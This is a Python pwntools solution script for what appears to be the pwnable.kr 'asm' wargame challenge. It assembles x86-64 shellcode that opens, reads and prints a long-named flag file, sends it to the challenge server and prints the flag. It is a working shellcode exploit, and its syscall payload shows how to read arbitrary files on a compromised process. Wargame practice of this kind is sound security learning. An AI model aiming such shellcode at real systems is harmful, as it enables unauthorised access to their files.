from pwn import *


def main():
    """
    References:

    - http://blog.rchapman.org/posts/Linux_System_Call_Table_for_x86_64/
    - https://cs.brown.edu/courses/cs033/docs/guides/x64_cheatsheet.pdf
    - https://defuse.ca/online-x86-assembler.htm
    - http://ref.x86asm.net/coder64.html
    """
    context(arch="amd64", os="linux")

    server = remote("pwnable.kr", 9026)
    if not server.connected():
        return

    flag_filename = (
        b"this_is_pwnable.kr_flag_file_please_read_this_file.sorry_the_file_nam"
        b"e_is_very_loooooooooooooooooooooooooooooooooooooooooooooooooooooooooo"
        b"oooooooooooooooooo0000000000000000000000000ooooooooooooooooooooooo000"
        b"000000000o0o0o0o0o0o0ong\x00"
    )
    flag_filename_len = len(flag_filename)
    if flag_filename_len % 8 != 0:
        flag_filename += (b"\x00" * (8 - (flag_filename_len % 8)))
    flag_filename_len = len(flag_filename)
    flag_len = 64

    # sys_open
    shellcode = b""
    # push the string
    for i in reversed(range(0, flag_filename_len, 8)):
        qword = flag_filename[i:(i + 8)]
        data = int.from_bytes(qword, byteorder="little")
        shellcode += asm(f"mov rax, {data}")
        shellcode += asm(f"push rax")
    shellcode += asm("""
        mov      rdi,rsp
        xor      rsi,rsi
        mov      rax,2
        syscall
    """)

    # sys_read
    shellcode += asm(f"""
        mov      rdx,{flag_len}
        mov      rsi,rsp
        mov      rdi,rax
        mov      rax,0
        syscall
    """)

    # sys_write
    shellcode += asm(f"""
        mov      rdx,{flag_len}
        mov      rsi,rsp
        xor      rdi,rdi
        add      rdi,0x01
        mov      rax,1
        syscall
    """)

    # exit
    shellcode += asm("""
        mov      rdi,0x0
        mov      rax,60
        syscall
    """)

    shellcode += b"\x00"

    # An alternative solution:
    # shellcode = asm(
    #     shellcraft.open(flag_filename) +
    #     shellcraft.read('rax', 'rsp', 30) +
    #     shellcraft.write(1, 'rsp', 30) +
    #     shellcraft.exit(0))

    server.send(shellcode)

    lines = server.recvall().strip().split(b"\n")
    flag = lines[-2]
    print(flag)

    server.close()


if __name__ == "__main__":
    main()
